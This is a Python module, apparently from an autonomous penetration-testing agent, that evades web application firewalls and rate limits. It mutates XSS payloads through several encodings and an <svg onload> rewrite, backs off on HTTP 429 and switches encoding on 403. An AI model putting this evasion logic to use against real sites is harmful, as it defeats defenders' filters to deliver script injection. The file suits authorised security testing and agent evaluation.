"""
E01-01 — Adaptive WAF & rate-limit evasion (stretch, P2).

"Detect HTTP 403/429 WAF signatures or throttling during an attack chain and autonomously
adapt request timing, payload encoding (URL/Unicode/hex), or alternate routes rather than
repeating a failing payload."

The key behaviour the rubric wants is RECOGNISING being blocked and CHANGING approach — not
blindly retrying. `adapt_and_send` does exactly that:
  * 429 (rate limit)  -> back off (wait), then retry the SAME payload
  * 403 (signature)   -> mutate the payload to a new ENCODING and retry
  * give up after the variants/backoffs are exhausted (no infinite loop — ties into M03-04)

Still inside the allowlist: evasion changes payload shape and timing, never the target.
"""

from __future__ import annotations

import time
from dataclasses import dataclass, field
from typing import Callable

from ..transport.http_client import HttpResult


# ---- payload encodings (WAF bypass variants) --------------------------------
def url_encode(p: str) -> str:
    from urllib.parse import quote
    return quote(p, safe="")


def double_url_encode(p: str) -> str:
    return url_encode(url_encode(p))


def mixed_case_tags(p: str) -> str:
    # <script> -> <ScRiPt>, onerror -> OnErRoR  (beats naive lowercase substring filters)
    import re
    def flip(m):
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group(0)))
    return re.sub(r"script|onerror|img|svg|alert", flip, p, flags=re.IGNORECASE)


def html_entity_encode(p: str) -> str:
    return "".join(f"&#{ord(c)};" for c in p)


def unicode_escape(p: str) -> str:
    return "".join(f"\\u{ord(c):04x}" if c in "<>\"'()" else c for c in p)


def alt_tag_svg(p: str) -> str:
    """Alternate route: rewrite a blocked <script>/onerror payload to an <svg onload=...>
    one that a naive signature blocklist (which only knows <script and onerror=) misses but
    that still executes in a browser."""
    import re
    m = re.search(r"<script>(.*?)</script>", p, re.IGNORECASE | re.DOTALL)
    js = m.group(1) if m else p
    js = re.sub(r"<[^>]+onerror\s*=\s*[\"']?([^\"'>]*)[\"']?>", r"\1", p) if not m else js
    return f"<svg onload={js}>"


ENCODERS: list[tuple[str, Callable[[str], str]]] = [
    ("identity", lambda p: p),
    ("mixed_case", mixed_case_tags),
    ("url_encode", url_encode),
    ("double_url_encode", double_url_encode),
    ("unicode_escape", unicode_escape),
    ("html_entity", html_entity_encode),
    ("alt_tag_svg", alt_tag_svg),
]


@dataclass
class EvasionAttempt:
    encoding: str
    payload: str
    status: int
    blocked: bool
    waited: float = 0.0


@dataclass
class EvasionResult:
    success: bool
    final: HttpResult | None
    attempts: list[EvasionAttempt] = field(default_factory=list)
    note: str = ""

    @property
    def encodings_tried(self) -> list[str]:
        return [a.encoding for a in self.attempts]


def adapt_and_send(
    send: Callable[[str], HttpResult],
    payload: str,
    *,
    is_success: Callable[[HttpResult], bool] | None = None,
    max_backoffs: int = 3,
    backoff_seconds: float = 0.4,
    sleep=time.sleep,
) -> EvasionResult:
    """`send(payload)` performs one request with the given (already-encoded) payload and
    returns an HttpResult. We decide success/blocked from its status and adapt."""
    is_success = is_success or (lambda r: r.status not in (403, 429) and r.status != 0)
    result = EvasionResult(success=False, final=None)

    for enc_name, enc in ENCODERS:
        shaped = enc(payload)
        backoffs = 0
        while True:
            r = send(shaped)
            waited = 0.0
            attempt = EvasionAttempt(enc_name, shaped, r.status,
                                     blocked=r.status in (403, 429))
            result.attempts.append(attempt)

            if is_success(r):
                result.success = True
                result.final = r
                result.note = f"succeeded with encoding '{enc_name}' after {len(result.attempts)} attempt(s)"
                return result

            if r.status == 429 and backoffs < max_backoffs:
                # rate-limited: WAIT and retry the same shape (timing adaptation)
                wait = backoff_seconds * (2 ** backoffs)
                sleep(wait)
                attempt.waited = wait
                backoffs += 1
                continue

            # 403 (signature) or exhausted backoffs -> change ENCODING (next outer loop)
            break

    result.note = "all encodings/backoffs exhausted; stopped (no infinite retry)"
    return result
